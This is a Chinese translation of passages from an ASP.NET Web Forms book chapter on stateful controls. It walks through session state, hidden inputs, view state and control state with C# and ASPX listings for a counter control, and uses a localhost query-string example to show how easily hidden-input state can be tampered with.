本章中的示例都依赖于声明式地应用控件，但正如我们在第 29 章中解释的，我们也可以以编程方式应用控件。对于服务器控件来说，这非常简单，因为我们只需使用`new`关键字实例化控件类即可。

对于用户控件来说，情况稍微复杂一些，因为存在单独的标记文件和代码隐藏文件，用于在运行时动态生成一个类。幸运的是，我们可以使用`Page`类定义的`LoadControl`方法来解决这个问题。在清单 31-24 中，你可以看到`Loader.aspx` Web 窗体的内容，我们已将其添加到示例项目中。

***清单 31-24***。`Loader.aspx` Web 窗体的内容

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Loader.aspx.cs" Inherits="Controls.Loader" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
</head>
<body>
    <form id="form1" runat="server">
        <div id="controlTarget" runat="server"></div>
    </form>
</body>
</html>
```

这个 Web 窗体包含一个服务器端`div`元素，我们将用它作为容器，来容纳一个我们以编程方式创建的`BasicCalc`控件。你可以在清单 31-25 中看到我们是如何做到这一点的，该清单展示了`Loader.aspx.cs`代码隐藏文件的内容。

***清单 31-25***。`Loader.aspx.cs`文件的内容

```
using System;
using System.Collections.Generic;
using Controls.Custom;

namespace Controls {
    public partial class Loader : System.Web.UI.Page {

        protected void Page_Load(object sender, EventArgs e) {

            BasicCalc calc = (BasicCalc)LoadControl("∼/Custom/BasicCalc.ascx");
            calc.Initial = 500;
            List<Calculation> calcs = new List<Calculation> {
                new Calculation { Value = 90, Operation = BasicCalc.OperationType.Plus },
                new Calculation { Value = 50, Operation = BasicCalc.OperationType.Minus }
            };
            calc.Calculations = calcs;
            controlTarget.Controls.Add(calc);
        }
    }
}
```

这是一个简单的例子，但我们一直保留到现在才讲的原因在于，集合属性需要特殊处理。当我们声明式地应用控件时，ASP.NET 基础设施会负责创建由属性类型指定的集合（本例中为`List<Calculation>`），然后根据元素创建集合类型的实例，并将它们添加到集合中。当以编程方式使用控件时，我们需要自己处理这些，这就是为什么我们在清单中创建了`List<Calculation>`对象，并用`Calculation`对象填充它。

![image](img/sq.jpg) **提示** 当你以编程方式使用控件时，无需注册控件；需要定义标签前缀和名称仅适用于声明式使用。

**总结**

在本章中，我们向你展示了创建有效自定义控件所需的核心功能。理解这些功能可以让你创建自己的控件——并且也能让你理解内置控件是如何运作的。当你在项目中无法从控件获得预期行为时，这一点会非常宝贵。

在第 32 章中，我们将向你展示如何在自定义控件中维护状态，特别是如何使用视图状态功能。

# 第 32 章

![image](img/frontdot.jpg)

## 有状态控件

任何 Web 应用程序框架中的一个基本问题，都是需要在一组无状态的 HTTP 请求中创建一致且持久的用户体验——这通过*状态数据*来处理。在第 18 章中，我们向你展示了 ASP.NET 提供的不同状态功能，在本章中，我们将回到这个主题，解释控件可用的选项。特别是，我们将描述*视图状态*功能，这是 ASP.NET 提供的最被广泛误解和误用的功能之一。

### 准备示例项目

对于本章，我们使用 Visual Studio ASP.NET `Empty Web Application` 项目模板创建了一个名为`ControlState`的项目。我们创建了一个名为`Custom`的文件夹，并在其中添加了一个名为`Counter.ascx`的用户控件。你可以在清单 32-1 中看到`Custom/Counter.ascx`文件的内容。

***清单 32-1***。`Custom/Counter.ascx`文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="Counter.ascx.cs" Inherits="ControlState.Custom.Counter" %>

<div>Left Counter: <%= LeftValue %></div>
<div>Right Counter: <%= RightValue %></div>
<div>
    <button name="<%= GetId("button") %>" value="<%= GetId("left") %>">Left</button>
    <button name="<%= GetId("button") %>" value="<%= GetId("right") %>">Right</button>
</div>
```

我们的用户控件由两个按钮组成，分别标记为`Left`和`Right`。目标是显示计数器，报告每个按钮被点击的次数。你可以在清单 32-2 中看到该控件的代码隐藏类。

***清单 32-2***。`Custom/Counter.ascx.cs`文件的内容

```
using System;

namespace ControlState.Custom {
    public partial class Counter : System.Web.UI.UserControl {

        public int LeftValue { get; set; }
        public int RightValue { get; set; }

        protected void Page_Load(object sender, EventArgs e) {
            string button = GetValue("button");
            if (button == GetId("left")) {
                LeftValue++;
            } else if (button == GetId("right")) {
                RightValue++;
            }
        }

        protected string GetValue(string name) {
            string id = GetId(name);
            return Request.Form[id] ?? Request[id];
        }

        protected string GetId(string name) {
            return string.
```



`Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);`  
`}`  
`}`  
`}`  

代码隐藏文件定义了 `LeftValue` 和 `RightValue` 属性，我们在代码块中使用这些属性来显示每个按钮的计数器——当我们将该控件应用于 Web 窗体时，也会使用这些属性来配置控件。我们的代码隐藏类包含确保元素名称唯一性的方法，并通过递增用户点击按钮所关联的属性来处理 `Load` 事件。

### 注册并应用用户控件

我们已在 `Web.config` 文件中注册了该用户控件，如清单 32-3 所示。

**清单 32-3**。在 Web.config 文件中注册用户控件

```xml
<?xml version="1.0"?>
<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />
      <pages>
        <controls>
          <add tagPrefix="CC" tagName="Counter" src="∼/Custom/Counter.ascx"/>
          <add tagPrefix="CC" assembly="ControlState" namespace="ControlState.Custom"/>
        </controls>
      </pages>
    </system.web>
</configuration>
```

我们在第 31 章中解释了用于注册控件的属性含义。请注意，我们添加了一个专门针对 `Counter.ascx` 控件的元素，同时还添加了一个用于注册 `Custom` 文件夹中所有服务器控件的元素——稍后当我们向示例中添加服务器控件时，将依赖于此元素。为了完成示例项目的准备工作，我们创建了一个名为 `Default.aspx` 的 Web 窗体，你可以在清单 32-4 中看到它。

**清单 32-4**。`Default.aspx` 文件的内容

```aspx-cs
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="ControlState.Default" %>

<!DOCTYPE html>

<html xmlns=" http://www.w3.org/1999/xhtml ">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Counter LeftValue="10" RightValue="10" runat="server" />
    </form>
</body>
</html>
```

该 Web 窗体只是用户控件的一个载体，因此标记内容很少，并且我们没有对默认的代码隐藏文件做任何修改。我们使用了在控件代码隐藏类中定义的属性来设置 `LeftValue` 和 `RightValue` 属性，这些属性用于设定控件的初始配置。

![image](img/sq.jpg) **提示** 如果你剪切并粘贴控件声明，Visual Studio 会向 `CC:Counter` 元素添加一个 `ID` 属性。请将其移除，使声明与清单一致，否则在后续的一些示例中你会得到不同的结果。

### 理解无状态性与控件生命周期

我们为示例项目创建的 `Counter` 控件并未按预期方式工作。你可以通过启动应用程序并依次点击每个按钮来发现问题，如图 图 32-1 所示。（`Default.aspx` Web 窗体将作为默认文档加载——详见第 22 章——这将加载 `Counter` 控件。）

![9781430242543_Fig32-01.jpg](img/9781430242543_Fig32-01.jpg)

图 32-1。点击控件按钮的效果

如果你先点击一个按钮，再点击另一个，那么你*没有*点击的那个按钮的计数器会重置为默认值，该默认值由 `Default.aspx` 文件中的元素设置。如果你反复点击同一个按钮，计数器只会递增一次，之后便不再变化。出现这个问题的原因是，每次请求都会创建一个新的 `Default.aspx` Web 窗体实例，这意味着会创建一个新的 `Counter` 控件实例，而该实例与处理*上一次*请求的 `Counter` 控件实例没有任何关联。每个请求都是独立处理的，遵循以下顺序：

1.  用户对 `Default.aspx` Web 窗体发起请求。
2.  ASP.NET 接收请求，并创建一个由 `Default.aspx` 生成的动态类实例，如第 12 章所述。
3.  当 `Default.aspx` 类被实例化时，由 `Counter.ascx` 生成的动态类实例也会被创建。
4.  使用 `Default.aspx` 中的配置元素来设置 `Counter` 控件的属性——这意味着 `LeftValue` 和 `RightValue` 属性被设置为 `10`。
5.  对于回发，表单数据用于检测哪个按钮被点击，然后 `LeftValue` 或 `RightValue` 属性会递增到 `11`。
6.  使用 `Default.aspx` Web 窗体和 `Counter` 控件生成 HTML 响应，控件标记中的代码块使用 `LeftValue` 和 `RightValue` 属性来显示按钮点击次数。

这个顺序适用于每个请求，这意味着 `LeftValue` 和 `RightValue` 属性只会被设置为 `10` 或 `11`。缺少的是当前请求与用户之前发出的任何请求之间的连续性。我们需要在第 4 步和第 5 步之间增加一些内容：

*   如果这不是对该 Web 窗体的第一次回发，则将 `LeftValue` 和 `RightValue` 属性设置为之前的计数器值。

这与我们在第 18 章中描述的基本问题相同：需要存储和检索数据，以创建跨越两个或多个无状态 HTTP 请求的有状态用户体验。针对这个问题的某些解决方案在 ASP.NET 中应用广泛——例如会话状态——但也有一些方法更专门地针对控件进行定制，甚至标准的状态管理功能在控件内部使用时也需要谨慎。在接下来的章节中，我们将向你展示为控件添加状态的不同方法，以及每种方法所涉及的问题。

### 使用会话状态

为控件添加状态的第一种技术是使用会话状态，我们在第 18 章中对此进行了描述。这种方法有一些好处：它可以用于存储复杂对象，并且数据安全地存储在服务器上。然而，它也有一些缺点：服务器所需的内存或存储量会增加，并且很容易产生被称为*死控件状态*、*僵尸控件状态*和*状态冲突*的问题。

死控件状态是指用户不再访问的 Web 窗体上的控件状态数据逐渐累积。这在处理身份验证或应用程序中其他一次性任务的控件中很常见。控件的状态数据被添加到会话中，但从未被重用，并且直到用户会话结束才会被删除。在大量用户生成此类数据的高流量 Web 应用程序中，死数据的数量可能非常可观。

当控件出现在应用程序不同部分的两个 Web 窗体上时，就会发生僵尸控件状态。第一个控件实例存储的状态数据被第二个实例无意中检索到，并用于将控件恢复到代表应用程序不同部分的状态——出于某种原因，我们在自定义日历控件中最常看到这种情况，控件的状态会重置为用户在会话中选择的第一个日期——例如出生日期，然后这个日期被用作旅行或约会的日期，尽管它已经是几十年前的事了。


### 状态冲突与基于表单的状态管理

状态冲突是僵尸数据的一种变体，但数据是由应用程序中的另一个组件设置或检索的，而不是由同一控件的另一个实例设置或检索的。这是任何共享数据都会出现的普遍问题，我们在第 18 章中曾提及此问题（并建议使用辅助类，例如我们在第 7 章中创建的类）。在清单 32-5 中，你可以看到我们如何将会话状态应用于`Counter.ascx.cs`代码隐藏文件。（我们无需对控件标记进行任何更改，因为状态管理需要为`LeftValue`和`RightValue`属性设置值，这些值随后会被`Counter.asax`文件中的代码片段使用）。

**清单 32-5.** 在`Counter.ascx.cs`文件中应用会话状态

```
using System;

namespace ControlState.Custom {
    public partial class Counter : System.Web.UI.UserControl {

        public int LeftValue { get; set; }
        public int RightValue { get; set; }

        protected void Page_Load(object sender, EventArgs e) {
            LoadStateData();
            string button = GetValue("button");
            if (button == GetId("left")) {
                LeftValue++;
            } else if (button == GetId("right")) {
                RightValue++;
            }
            SaveStateData();
        }

        private void LoadStateData() {
            LeftValue = (Session[GetSessionKey("left")] as int?) ?? LeftValue;
            RightValue = (Session[GetSessionKey("right")] as int?) ?? RightValue;
        }

        private void SaveStateData() {
            Session[GetSessionKey("left")] = LeftValue;
            Session[GetSessionKey("right")] = RightValue;
        }

        protected string GetSessionKey(string name) {
            return string.Format("{0}{1}{2}", Request.Path, IdSeparator, GetId(name));
        }

        protected string GetValue(string name) {
            string id = GetId(name);
            return Request.Form[id] ?? Request[id];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

我们定义了`LoadStateData`和`SaveStateData`方法，用于从会话功能中保存和检索数据值。为了避免僵尸数据和冲突，我们添加了一个`GetSessionKey`方法，该方法生成一个键，将请求路径与控件层次结构的详细信息结合起来。因此，例如，当我们向`GetSessionKey`方法传递`left`作为参数时，我们会得到如下所示的键：

```
ctl01_left
```

这种方法降低了问题出现的可能性——但并未完全消除问题，因为其他组件也可能创建相同的键。

### 通过表单元素添加状态

为控件添加状态的下一种技术是向响应中添加包含状态数据的隐藏`input`元素。当表单回发到应用程序时，这些`input`元素会被提交。这种技术的主要好处是它不会将状态数据存储在服务器上——这意味着没有僵尸数据或冲突问题，并且对服务器上会话数据存储的需求也更少。在清单 32-6 中，你可以看到我们如何将`input`元素添加到`Counter.ascx`文件中。

**清单 32-6.** 向`Custom/Counter.ascx`文件添加隐藏输入元素

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="Counter.ascx.cs" Inherits="ControlState.Custom.Counter" %>

<input type="hidden" name="<%= GetId("left") %>" value="<%= LeftValue %>" />
<input type="hidden" name="<%= GetId("right") %>" value="<%= RightValue %>" />

<div>Left Counter: <%= LeftValue %></div>
<div>Right Counter: <%= RightValue %></div>
<div>
    <button name="<%= GetId("button") %>" value="<%= GetId("left") %>">Left</button>
    <button name="<%= GetId("button") %>" value="<%= GetId("right") %>">Right</button>
</div>
```

在清单 32-7 中，你可以看到我们如何使用`input`元素，该清单展示了`Counter.ascx.cs`代码隐藏文件的内容。

**清单 32-7.** `Custom/Counter.ascx.cs`文件的内容

```
using System;

namespace ControlState.Custom {
    public partial class Counter : System.Web.UI.UserControl {

        public int LeftValue { get; set; }
        public int RightValue { get; set; }

        protected void Page_Load(object sender, EventArgs e) {
            LoadStateData();
            string button = GetValue("button");
            if (button == GetId("left")) {
                LeftValue++;
            } else if (button == GetId("right")) {
                RightValue++;
            }
        }

        private void LoadStateData() {
            int temp;
            if (int.TryParse(GetValue("left"), out temp)) {
                LeftValue = temp;
            }
            if (int.TryParse(GetValue("right"), out temp)) {
                RightValue = temp;
            }
        }

        protected string GetValue(string name) {
            string id = GetId(name);
            return Request.Form[id] ?? Request[id];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

使用这种方法，我们不需要显式保存状态值，因为标记中的代码片段会在生成响应时被求值，并生成如下所示的`input`元素：

```
<input type="hidden" name="ctl01_left" value="12" />
<input type="hidden" name="ctl01_right" value="12" />
```

我们在处理`Load`事件时调用`LoadStateData`，并从表单值中检索状态数据——这为我们提供了计数器正常工作所需的请求间连续性。

然而，使用`input`元素存储状态数据也有缺点。首先，我们必须负责准备状态数据，使其能够通过一个或多个`input`元素的`value`属性来表达——这意味着我们仅限于简单的字符串值，除非我们准备开始序列化更复杂的数据结构。

`input`元素也很容易被篡改，这意味着对于任何需要安全保护或用于验证应用程序功能授权权限的数据，都必须谨慎使用。要了解用户篡改状态数据有多么简单，请启动应用程序并请求以下 URL（你需要更改端口号以匹配你系统上 IIS Express 使用的端口）：

```
http://localhost:56823/Default.aspx?ctl01_left=100&ctl01_right=50
```

如果没有可用的表单数据，我们的`GetValue`方法会回退到使用组合数据值集合，这意味着我们添加到查询字符串中的状态值会被示例应用程序加载并应用。

最大的缺点是状态数据会被添加到每个请求和响应中，增加了客户端需要传输的带宽量，并增加了应用程序所需的总体带宽。每个请求几个字节可能看起来不是什么大问题——但大多数控件状态比两个`int`值要复杂得多，而在高流量 Web 应用程序中，带宽是一个主要的成本因素。



### 使用视图状态

视图状态功能采用了隐藏的 `input` 元素方法，但使其更易于使用和操作，并解决了一些篡改问题。为了开始使用视图状态，我们从 `Custom/Counter.ascx` 文件中移除了隐藏的 `input` 元素，如清单 32-8 所示。我们不再需要这些元素，因为服务器端的 `form` 元素会自动将数据添加到响应中。

**清单 32-8**. `Custom/Counter.ascx` 文件的内容

```
<%@ Control Language="C#" AutoEventWireup="true"
    CodeBehind="Counter.ascx.cs" Inherits="ControlState.Custom.Counter" %>

<div>Left Counter: <%= LeftValue %></div>
<div>Right Counter: <%= RightValue %></div>
<div>
    <button name="<%= GetId("button") %>" value="<%= GetId("left") %>">Left</button>
    <button name="<%= GetId("button") %>" value="<%= GetId("right") %>">Right</button>
</div>
```

在清单 32-9 中，你可以看到我们如何在 `Counter` 控件的代码隐藏文件中使用视图状态功能。

**清单 32-9**. 在 `Custom/Counter.ascx.cs` 文件中使用视图状态功能

```
using System;

namespace ControlState.Custom
{
    [Serializable]
    public class CounterControlState {
        public int LeftValue { get; set; }
        public int RightValue { get; set; }
    }

    public partial class Counter : System.Web.UI.UserControl {

        public int LeftValue { get; set; }
        public int RightValue { get; set; }

        protected void Page_Load(object sender, EventArgs e) {
            LoadStateData();
            string button = GetValue("button");
            if (button == GetId("left")) {
                LeftValue++;
            } else if (button == GetId("right")) {
                RightValue++;
            }
            SaveStateData();
        }

        private void LoadStateData() {
            CounterControlState state = ViewState["mystate"] as CounterControlState;
            if (state != null) {
                LeftValue = state.LeftValue;
                RightValue = state.RightValue;
            }
        }

        private void SaveStateData() {
            ViewState["mystate"] = new CounterControlState {
                LeftValue = this.LeftValue,
                RightValue = this.RightValue
            };
        }

        protected string GetValue(string name) {
            string id = GetId(name);
            return Request.Form[id] ?? Request[id];
        }

        protected string GetId(string name) {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

视图状态功能允许我们采用不同的方法来存储状态数据——我们创建了一个 `CounterControlState` 类来存储状态，而不是存储单个值。我们本可以像之前的示例那样存储单个值，但在这里我们想强调的是，视图状态功能使得在请求中存储状态信息与使用我们在第 18 章中描述的更通用的状态功能存储数据非常相似。

![image](img/sq.jpg) **提示** 你必须将 `Serializable` 属性应用于你想要使用视图状态功能存储的自定义类。.NET 类库中最常用的类可以毫无问题地进行序列化。

你可以通过启动应用程序并查看请求 `Default.aspx` Web 窗体时发送到浏览器的 HTML 文档，来查看添加到响应中的视图状态数据。

你将看到如下元素：

```
<div class="aspNetHidden">
```

`<input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE" value="AnwSY/v8BpK1fJuEyFM3Fxqs6kj5oLr5SyBv8xLljy4oqpJXp8kXMR2WfgwUW6Rs9qlekjX49kSELwQKO1kTIbmEgr6KUHao4xW1u9sXR0uxXxoWEqen5MgIZeYcR7eVYYv9QntOgFKa1qYmNWQGJJtAHzhO/m474F0gOnMmMemd3EOXfniIYUWAXAT3RyPAme7XkuIbmzgZYkSakglzYEWNeRVY10yJB9WbvS8vo4UYgSWmjCMEp4I2Ojs19gjFK9iborcDIMejBnPC6DjIU7SnFJ+P+e9cUcbqpLML9dkKdG4VlUxR/CMqxxoJylw1wEHPqQ0NNDAqYMqMZY0lBCxGEiWqxngh5XnsWl+zLrWjpg9vw7zo54N/aAfPISiaqe2bhSHvzMxY1aUadw2xlRXPNlEXEBa1ueLxL0xW5cU=" />`

```
</div>
```

我们的状态对象已被序列化、编码并存储在隐藏的 `input` 元素的 `value` 属性中，这意味着用户看不到这些数据，但在提交表单时，这些数据仍会随请求一起发送到服务器。

根据视图状态的配置方式，数据会被加密并进行加密签名，这使得恶意用户更难编辑视图状态并破坏应用程序。但是，正如你将看到的，控件对视图状态数据的编码方式没有任何发言权，这意味着你绝不应使用视图状态功能存储敏感或重要数据。

![image](img/sq.jpg) **注意** 在触发 `Load` 事件之前，视图状态数据不可用。有关 `Load` 事件和控件生命周期其余部分的详细信息，请参阅第 16 章。

视图状态功能通过 `ViewState` 属性呈现给控件，该属性返回一个按键索引的集合。当我们在视图状态中存储数据时，我们使用了以下语句：

```
...
ViewState["mystate"] = new CounterControlState {
    LeftValue = this.LeftValue,
    RightValue = this.RightValue
};
...
```

当我们检索状态数据时，我们使用如下语句：

```
...
CounterControlState state = ViewState["mystate"] as CounterControlState;
...
```

请注意，我们无需采取任何措施来避免键冲突。视图状态数据的存储方式使得每个控件都能引用其数据，而无需创建唯一的键——这就是为什么我们能够使用像 `mystate` 这样的键，而这种键在会话和应用程序存储中会引起问题（甚至在你像上一节演示的那样创建自己的隐藏 `input` 元素时也是如此）。

![image](img/sq.jpg) **提示** 来自请求的视图状态数据不会自动应用于响应。你必须记得每次都设置视图状态数据。

这种灵活性和对象序列化能力的缺点是视图状态数据变得相当庞大。在我们的示例中，视图状态数据占发送到浏览器的总数据的 87%——当然，当浏览器提交表单时，相同的数据会不成比例地庞大。请记住，我们只是存储了几个 `int` 值；这就是为什么视图状态让 ASP.NET 声名狼藉，以及为什么在不谨慎使用时会导致如此多问题的原因。

### 使用控件状态

如果你正在编写一个完整的 ASP.NET Framework 应用程序，视图状态带来的最大问题是添加到请求中的数据量。如果你正在编写一个控件，视图状态的最大问题是它可能被禁用——无论是针对整个应用程序，还是仅针对你的控件的一个实例。为了演示这可能产生的影响，我们在应用于 `Default.aspx` Web 窗体的 `Counter` 控件上禁用了视图状态，如清单 32-10 所示。

**清单 32-10**. 在 `Default.aspx` 文件中禁用 `Counter` 控件的视图状态

```
<%@ Page Language="C#" AutoEventWireup="true"
    CodeBehind="Default.aspx.cs" Inherits="ControlState.Default" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
```



```html
<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style>
        div { margin-bottom: 10px; }
    </style>
</head>
<body>
    <form id="form1" runat="server">
        <CC:Counter LeftValue="10" RightValue="10" runat="server" EnableViewState="false" />
    </form>
</body>
</html>
```

通过将`EnableViewState`属性设置为`false`，我们阻止了`Counter`控件的此实例存储视图状态数据。（但仅此实例——同一控件在相同 Web 窗体或应用程序其他位置应用的其他实例仍能存储数据，我们稍后将解释。）您可以通过启动应用程序、请求`Default.aspx`Web 窗体并点击`Counter`控件生成的按钮来查看效果。`EnableViewState`属性阻止控件状态被添加到响应中，即使控件的代码隐藏类正在通过`ViewState`属性存储数据。其效果是控件恢复为无状态——且无用。

这里潜在的问题是我们一直在误用视图状态——尽管是故意为之以创建此示例。视图状态*仅*应用于存储控件在处理请求时可以重新创建的状态信息——这允许控件在视图状态被禁用时继续运行，从而使应用程序开发者能够决定控件是否可以使用视图状态。控件无法重新创建的状态数据可以使用*控件状态*功能存储。控件状态使用与视图状态相同的隐藏`input`元素，但它不能被禁用。您可以在清单 32-11 中看到我们如何更新`Custom/Counter.ascx.cs`文件以使用控件状态。

***清单 32-11***. 在`Custom/Counter.ascx.cs`文件中使用控件状态

```csharp
using System;

namespace ControlState.Custom
{
    [Serializable]
    public class CounterControlState
    {
        public int LeftValue { get; set; }
        public int RightValue { get; set; }
    }

    public partial class Counter : System.Web.UI.UserControl
    {
        public int LeftValue { get; set; }
        public int RightValue { get; set; }

        protected void Page_Init(object sender, EventArgs e)
        {
            Page.RegisterRequiresControlState(this);
        }

        protected void Page_Load(object sender, EventArgs e)
        {
            if (IsPostBack)
            {
                string button = GetValue("button");
                if (button == GetId("left"))
                {
                    LeftValue++;
                }
                else if (button == GetId("right"))
                {
                    RightValue++;
                }
            }
        }

        protected override object SaveControlState()
        {
            return new CounterControlState
            {
                LeftValue = this.LeftValue,
                RightValue = this.RightValue
            };
        }

        protected override void LoadControlState(object savedState)
        {
            CounterControlState state = savedState as CounterControlState;
            if (state != null)
            {
                LeftValue = state.LeftValue;
                RightValue = state.RightValue;
            }
        }

        protected string GetValue(string name)
        {
            string id = GetId(name);
            return Request.Form[id] ?? Request[id];
        }

        protected string GetId(string name)
        {
            return string.Format("{0}{1}{2}", ClientID, ClientIDSeparator, name);
        }
    }
}
```

控件状态默认不被使用，我们必须请求将其应用于我们的控件。我们通过调用`RegisterRequiresControlState`方法来实现，该方法由`Page`类（Web 窗体代码隐藏类的基类）定义。我们可以通过`Control.Page`属性获取`Page`类的实例，该方法的参数是需要控件状态功能的控件（我们使用了关键字`this`来引用当前控件），从而得到以下语句：

```csharp
... Page.RegisterRequiresControlState(this); ...
```

![image](img/sq.jpg) **注意**：使用控件状态时的一个常见错误是调用`Page.RegisterControlState`方法而不是`Page.RegisterRequiresControlState`。不会报告错误，但您的控件状态将不会被存储。

Microsoft 建议在响应`Init`事件时调用`RegisterRequiresControlState`方法，这正是我们在示例中所做的（尽管我们经常在处理`Load`事件时调用该方法而不会遇到任何问题）。

要存储状态数据，我们重写`SaveControlState`方法。此方法在生成响应时被调用，我们从此方法返回的`object`作为请求的一部分被存储，使用与视图数据相同的基本机制。要恢复状态数据，我们重写`LoadControlState`方法，该方法接收控件在请求中存储的状态数据对象。我们不必直接调用这些方法；它们作为请求处理过程的一部分被自动调用。

要查看使用控件状态的效果，只需启动应用程序并确保请求`Default.aspx`Web 窗体。当您点击控件生成的按钮时，计数器将正常工作，即使在`Default.aspx`Web 窗体中控件的视图状态保持禁用。如果您查看发送到浏览器的源 HTML，您将看到一组用于存储数据的熟悉元素：

```html
<div class="aspNetHidden">
    <input type="hidden" name="__VIEWSTATE" id="__VIEWSTATE"
        value="...data removed for brevity" />
</div>
```

为简洁起见，我们已从此清单中删除了数据——我们的重点是强调控件状态的工作方式与视图状态完全相同，但即使在视图状态被禁用时也能继续工作。

![image](img/sq.jpg) **注意**：作为控件的开发者，您需要负责任地使用控件状态，仅存储使控件运行所需的最少量数据。在处理请求时可以重新创建的状态数据应存储在视图状态中。

### 管理应用程序视图状态

有两种看待视图状态的方式——从应用程序开发者的角度和从控件作者的角度。当然，这两个角色经常由同一位开发者扮演，但情况并非总是如此，考虑在编写应用程序中不同组件时我们拥有的不同优先级仍然有帮助。

我们将从构建应用程序并应用其他地方创建的控件（包括 Microsoft 随 ASP.NET 框架提供的内置控件）时管理视图状态开始。当您构建应用程序时，主要考虑因素是是否启用视图状态，以及如果启用，如何配置它。我们将在接下来的部分中介绍这些选项。为了演示视图状态可以配置的方式，我们在`Custom`文件夹中创建了一个名为`SimpleTime.cs`的类文件，并使用它创建了一个使用视图状态的基本服务器控件。您可以在清单 32-12 中看到`Custom/SimpleTime.cs`文件的内容。

***清单 32-12***. `Custom/SimpleTime.cs`文件的内容

```csharp
using System;
using System.Web.UI;
using System.Web.UI.WebControls;

namespace ControlState.Custom
{
    public class SimpleTime : WebControl
    {
        private string timestamp;
        private bool stateful;

        public SimpleTime()
        {
            Load += (src, args) =>
            {
                if ((timestamp = ViewState["time"] as string) !
```



```csharp
= null) { 
    stateful = true; 
} else { 
    timestamp = DateTime.Now.ToLongTimeString(); 
} 
}; 
PreRender += (src, args) => { 
    ViewState["time"] = timestamp; 
}; 
} 

protected override void RenderContents(HtmlTextWriter writer) { 
    writer.RenderBeginTag(HtmlTextWriterTag.Div); 
    writer.Write(string.Format("Time: {0} ({1})", 
        timestamp, stateful ? "State" : "New")); 
    writer.RenderEndTag(); 
} 
} 
}
```

这是一个服务器控件，用于生成包含时间戳的 `div` 元素。视图状态用于存储时间戳，以便在多次请求中显示相同的值——同时会生成一个新的时间戳。这是一个简单的演示，展示了视图状态应如何使用——即作为一种存储数据的方式，这些数据在视图状态被禁用时可以在客户端重新生成。它还演示了在服务器控件中使用视图状态与在用户控件中使用完全相同。

我们不需要在 `Web.config` 文件中注册该控件，因为在本章开头设置示例项目时，我们已经在 `Custom` 文件夹中为服务器控件添加了一个元素。我们*确实*需要一个 Web 窗体来应用 `SimpleTime` 控件，在列表 32-13 中，你可以看到 `SimpleState.aspx` 文件的内容。

**列表 32-13.** SimpleState.aspx 文件的内容

```aspx-cs
<%@ Page Language="C#" AutoEventWireup="true" 
    CodeBehind="SimpleState.aspx.cs" Inherits="ControlState.SimpleState" %>

<!DOCTYPE html>

<html xmlns="http://www.w3.org/1999/xhtml">
<head runat="server">
    <title></title>
    <style> div { margin-bottom: 10px;} </style>
</head>
<body>
    <form id="form1" runat="server">
        <div><cc:SimpleTime runat="server" /></div>
        <div>视图状态工作正常：<%= ViewStateWorks %></div>
        <div>控件状态工作正常：<%= ControlStateWorks %></div>
        <button type="submit">提交</button>
    </form>
</body>
</html>
```

这个 Web 窗体包含 `SimpleTime` 控件、一个用于将表单提交到服务器的 `button`，以及两个代码片段，我们将用它们来报告视图状态和控件状态功能是否已启用。除了测试这些功能是否可用且正常工作外，我们不将视图状态或控件状态用于任何其他目的。我们同时报告两者，以演示控件状态无法被禁用——这是许多 ASP.NET 框架新手在亲眼看到确认之前不愿接受的事实。你可以在列表 32-14 中看到我们如何实现代码片段所显示的属性，该列表展示了 `SimpleState.aspx.cs` 代码隐藏文件的内容。

**列表 32-14.** SimpleState.aspx.cs 文件的内容

```csharp
using System;
using System.Web.UI;

namespace ControlState {
    public partial class SimpleState : System.Web.UI.Page {

        protected void Page_Init(object sender, EventArgs e) {
            RegisterRequiresControlState(this);
        }

        protected void Page_Load(object sender, EventArgs e) {
            if (IsPostBack) {
                ViewStateWorks = ViewState["state"] != null;
            }
            ViewState["state"] = "some state data";
        }

        protected override object SaveControlState() {
            return "some control state data";
        }

        protected override void LoadControlState(object savedState) {
            ControlStateWorks = savedState != null;
        }

        protected bool? ViewStateWorks { get; set; }
        protected bool? ControlStateWorks { get; set; }
    }
}
```

![image](img/sq.jpg) **提示** 请注意，我们能够在 Web 窗体代码隐藏类中使用控件状态——这是因为 `Page` 类（Web 窗体代码隐藏类的基类）派生自 `System.Web.UI.Control`，而后者是所有 ASP.NET 控件的基类。

你可以通过启动应用程序、请求 `SimpleState.aspx` Web 窗体并单击 `Submit` 按钮来查看此 Web 窗体的工作方式。你将看到类似图 32-2 的显示效果。

![9781430242543_Fig32-02.jpg](img/9781430242543_Fig32-02.jpg)

图 32-2. 测试视图状态和控件状态

当你提交表单时，可以看到视图状态和控件状态的测试结果。当视图状态用于存储时间戳时，`SimpleTime` 控件将显示带有 `State` 消息的时间；当视图状态不可用时，则显示 `New`。

### 配置应用程序视图状态

可以使用 `Web.config` 文件为整个应用程序配置视图状态。在列表 32-15 中，你可以看到我们为配置整个应用程序的视图状态所做的添加。

**列表 32-15.** 在 Web.config 文件中禁用视图状态

```xml
<?xml version="1.0"?>

<configuration>
    <system.web>
      <compilation debug="true" targetFramework="4.5" />
      <httpRuntime targetFramework="4.5" />

      <pages enableViewState="true" viewStateEncryptionMode="Auto"
           enableViewStateMac="true">
        <controls>
         <add tagPrefix="CC" tagName="Counter" src="~/Custom/Counter.ascx"/>
         <add tagPrefix="CC" assembly="ControlState" namespace="ControlState.Custom"/>
        </controls>
      </pages>
    </system.web>

</configuration>
```

`system.web.pages` 元素定义了三个属性，用于配置所有 Web 窗体的视图状态。这些属性在表 32-1 中进行了描述。

**表 32-1.** `pages` 元素定义的视图状态属性

| 名称 | 描述 |
| --- | --- |
